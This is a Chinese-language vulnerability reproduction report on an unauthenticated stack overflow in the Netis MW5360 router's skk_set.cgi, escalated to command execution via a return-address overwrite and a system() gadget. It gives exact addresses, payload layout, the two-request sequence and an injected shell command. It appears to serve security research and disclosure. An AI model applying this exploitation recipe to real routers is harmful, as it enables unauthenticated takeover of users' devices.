# VULN-mw5360-74-rce-br-host-vendor —— Netis MW5360 V1.0.1.7563 skk_set.cgi br_host_vendor_set/vendor Base64decode 栈溢出到可控 $ra → system() 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，基址 0x400000）→ `/cgi-bin/skk_set.cgi` →
  `skk_set` 0x419790 → `loop_set` 0x4193b4 → `CGI_SET_FUNC_MAP` 0x43b2a0 第 66 项
  `br_host_vendor_set`（表项 0x43b7c8）→ **`set_br_host_vendor` 0x418f94**。
- 类型：未认证栈缓冲区溢出（CWE-121）→ 覆写已保存的 `$ra`/`$fp` 为攻击者选定的
  32 位值 → 控制流劫持 → `jal system@plt`（0x429ca0）执行攻击者命令（CWE-94）。
  这是 **VULN-mw5360-47** 的同一条溢出（`set_br_host_vendor` 里 `Base64decode`
  无界写 `$fp+0x2c` 的栈槽，原条目只证崩溃 7.5），本轮把它从「只到崩溃」推进到
  「可控 `$ra`/`$fp` → 命令执行」；VULN-47 的条目和结论没有改动。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`
  - 第一步（把命令写进共享 MIB）：`mode_name=skk_set&time_set=1&deviceName=<cmd>`
    （oid 0x158，pMib+0x1b，65 字节）；`<cmd>` 形如
    `:;echo <REPRO_NONCE>>/tmp/v74_pwn;kill -9 $PPID #`
  - 第二步（溢出）：`mode_name=skk_set&br_host_vendor_set=1&mac=02:11:22:33:44:55&
    vendor=base64(75B)`（不带 Cookie；`skk_get.cgi?...routerState` 返回
    `"login_flag":"0"`）。
- 溢出与劫持细节：
  - `set_br_host_vendor` 帧 0x78：`sw ra,0x74(sp)`、`sw fp,0x70(sp)`、`move fp,sp`；
    缓冲区 `B = $fp+0x2c`；`vendor` 解码经 `Base64decode`（PLT 0x42a370，无长度
    参数）写入 B：`0x419040 addiu t8,fp,0x2c; ... 0x41904c jal Base64decode`。
  - 解码 0x4b（75）字节时，Base64decode 末尾的 NUL 写到 B+0x4b，正好是保存的
    `$ra`（`$fp+0x74` = B+0x48..B+0x4b）的最高字节 → `$ra = 0x00410238`
    （B+0x44 = 保存的 `$fp`，由解码字节直接给出）。
  - 收尾 `0x4190b0 move sp,fp; lw ra,0x74(sp); lw fp,0x70(sp); addiu sp,sp,0x78;
    0x4190c0 jr ra` → 跳到 gadget 0x410238：
    `addiu t8,fp,0xa0; move a0,t8; jal 0x429ca0 (system@plt)`。
  - 保存的 `$fp = DEST-0xa0` → `$a0 = DEST = pMib+0x1b`（共享 MIB 的 deviceName
    字符串，来自同一未认证 skk_set）。命令串放共享 MIB 是因为 portfw_check /
    set_br_host_vendor 栈上的字符串在 `system()` 复用的 sp 之下，会被 system 栈帧
    覆盖。
  - 本次抓包运行：B = 0x2b2ab934，`$fp` = 0x2b47ff7b，DEST = pMib+0x1b = 0x2b48001b
    （pMib = 0x2b480000）。
- 前置条件（同 VULN-47）：`find_nHost(mac, host_list)` 必须命中，即 br_host host
  列表（SysV shm，count +0xb0，记录 +0xb4 起 stride 0x60，MAC 在 record+4）里有
  该 MAC 的条目。真机上由 br_host 内核模块填充；本 qemu lab 无该模块（host 列表
  为空），PoC 用 `docker exec` + `/proc/<boa>/mem` 往 shm 写一条 host 记录
  （MAC 02:11:22:33:44:55）作 lab seeding（与 VULN-47 相同）。
- 证据（本目录）：
  - `evidence/VULN-mw5360-74-rce-br-host-vendor.pcap` —— **148 帧**真实抓包，
    sha256 `2ffa2ce8d0a8cd0affefb4313127edbb32aa81e8c1fa6e3116595ca5402095d6`，
    本次运行 nonce `RV-3e424dceb1a0dac3af7622b8`（PCAP 原始字节里出现，repro-verify 已校验）
  - `poc/vuln-mw5360-74-rce-br-host-vendor.py` —— 独立可跑，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、两次未认证 POST；AC:L 按「host 列表里有至少一个客户端」
  是局域网常态——和 VULN-47 同口径；若把该前置算 AC:H 则 7.1，仍属 High）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler`
  0x407900 的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`）。
- 前置条件：br_host host 列表里有一条 MAC 等于表单 `mac` 的记录（见 §1）。
  真机由 br_host 内核模块维护；本 lab 没有该模块，PoC 用
  `docker exec` + `/proc/<boa-pid>/mem` 向 0x4000 的 SysV shm（/SYSV00004fd9，
  boa 里映射在 0x2b700000）写 count=1 与 MAC 02:11:22:33:44:55，并用
  `skk_get.cgi?...app=arpList` 的 `"arp_mac":"02:11:22:33:44:55"` 确认 seeding 生效。
  这一步是 lab 适配，不是漏洞步骤。
- PoC 的校准请求与利用请求使用**相同表单与 body 长度**（`vendor` 均为 100 字符
  base64 = 75 字节解码；base64 的 `+ / =` 保持字面不做百分号转义，使 body 长度
  与内容无关），从而 qemu-user 下两次请求的 guest 栈布局一致（B 稳定）。
- PoC 的 lab 观测手段：通过端口反查容器，用 `docker exec /hostbin/busybox` 读
  `/proc/<pid>/mem`（8 MiB guest 栈、SysV 共享 MIB 映射）与 `/proc/<pid>/maps`，
  校准 B 与 DEST，并用 `cat /tmp/v74_pwn` 读回标记。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；判据是容器内 `/tmp/v74_pwn`
  内容 == 本次 `REPRO_NONCE`，被利用的 CGI 进程退出，boa 仍 200。
- 只测了 `br_host_vendor_set` 这一路，未测其它 handler。

## 3. 复现环境

- 镜像：tag `netis-mw5360:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`；
  MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_w7c98 <镜像>`（只发布 80/tcp；
  抓包运行宿主端口 56749，`docker port` 现查）
- 抓包：宿主机 `lo0`，filter `tcp port 56749`；PoC 走 127.0.0.1 且
  `ProxyHandler({})` 禁用代理，所有请求带 `X-Repro-Nonce`

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7c98 "$IMG"
PORT=$(docker port mw5360_w7c98 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-74-rce-br-host-vendor.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-74-rce-br-host-vendor \
    --iface lo0 --capture-port $PORT --max-secs 30 --json
# 末行 REPRO_VERDICT: PASS
```

## 5. 判定依据

- PCAP：148 帧，sha256 `2ffa2ce8d0a8cd0affefb4313127edbb32aa81e8c1fa6e3116595ca5402095d6`，
  运行 nonce `RV-3e424dceb1a0dac3af7622b8`（PCAP 原始字节中 9 个 HTTP 请求的头里均带
  `X-Repro-Nonce`；`repro-verify.sh` 的 nonce 校验通过）。
- 请求序列：`GET /login.html` → `GET routerState`（login_flag=0）→ 未 seeding 的
  `br_host_vendor_set`（返回 `["1"]`）→ seeding（docker exec）→ `GET arpList`
  （含 `arp_mac`）→ 对照 `vendor=base64("ok")` → `time_set=1&deviceName=<cmd>` →
  校准 `br_host_vendor_set`（75B spin payload）→ 利用 `br_host_vendor_set`
  （75B exploit payload）→ `GET /login.html`。
- 关键响应字节：precondition HTTP 200 `["1"]`；对照 HTTP 200 `["SUCCESS"]`；
  deviceName 写 HTTP 200 `["SUCCESS"]`；利用请求 HTTP 200 空 body（CGI 被
  `kill -9 $PPID` 杀掉）。
- 静态依据：`set_br_host_vendor` 0x418f94（帧 0x78、`sw ra,0x74(sp)`、
  `sw fp,0x70(sp)`、`B=$fp+0x2c`、`Base64decode` 调用点 0x41904c、epilogue
  0x4190c0 `jr ra`）；gadget 0x410238（`addiu t8,fp,0xa0; move a0,t8; jal 0x429ca0`）；
  `system@plt` 0x429ca0；deviceName oid 0x158 / pMib+0x1b（size 65，type 2）。
- 校准实测（本次运行）：spun CGI 的 8 MiB 栈里 SIG `11 11 11 11 34 65 41 00` →
  B=0x2b2ab934；`/proc/<pid>/maps` 的 SYSV 0x2b480000-0x2b48b000 在偏移 0x1b 处含
  `<cmd>` → DEST=0x2b48001b。
- 利用实测：saved `$fp`=0x2b47ff7b（=DEST-0xa0），saved `$ra`=0x410238；
  `/tmp/v74_pwn` == `RV-3e424dceb1a0dac3af7622b8`；被利用的 skk_set.cgi 进程消失，
  boa `GET /login.html` 200。

## 6. 对照表

| 步骤 | 输入 | 观察 | 结论 |
|---|---|---|---|
| 基线 | `GET /login.html` | HTTP 200 | boa 正常 |
| 未认证 | `GET routerState` | `login_flag=0` | 未登录可达 |
| 前置对照 | 未 seeding 的 `br_host_vendor_set` | HTTP 200 `["1"]`（find_nHost 失败） | 前置成立 |
| seeding | docker exec 写 br_host shm | `arpList` 含 `arp_mac=02:11:22:33:44:55` | lab 前置就绪 |
| 对照 | `vendor=base64("ok")` | HTTP 200 `["SUCCESS"]`；标记不存在 | 正常长度不触发 |
| 前置 | `time_set=1&deviceName=<cmd>` | `["SUCCESS"]`；pMib+0x1b 含 cmd | 命令就位共享 MIB |
| 校准 | 75B spin（`$ra=0x416534` `$fp=0x11111111`） | CGI 自旋；找到 SIG 与 B；MIB 0x1b 含 cmd | 布局/地址确认 |
| 利用 | 75B（`$ra=0x410238` `$fp=DEST-0xa0`） | `/tmp/v74_pwn` == nonce；CGI 消失；boa 200 | RCE |

## 7. 没测 / 边界

- 只在本 Docker lab（qemu-mipsel-static 11.1.2，无 ASLR）上验证；未测真实设备。
- 真机上 host 列表由 br_host 内核模块填充，本 lab 用 /proc/boa/mem 写入一条记录
  模拟（lab 适配）；PoC 依赖这一 docker exec 观测/播种通道。
- 地址（B、pMib）为 qemu-user 下的稳定值，PoC 每次现场校准而不硬编码。
- 命令长度受 deviceName 65 字节限制（本 PoC cmd 63 字符含 27 字符 nonce）。
- `time_set=1` 请求还会触发 `/bin/script/time.sh`（lab binfmt 限制导致该脚本报
  exec-format 错，属 lab 现象，与本条无关）。
- 未测同一 `Base64decode` 之外的 set_br_host_vendor 其它字段。

## 8. 参考

- VULN-mw5360-47-stkof-br-host-vendor（同一溢出，仅崩溃 7.5）
- VULN-mw5360-73-rce-portfwcheck-comment（本轮同技法，portfw_check 溢出 → RCE）
- VULN-mw5360-49 / 70 / 71 / 72（同类 Base64decode 溢出 → system() 的前几条）
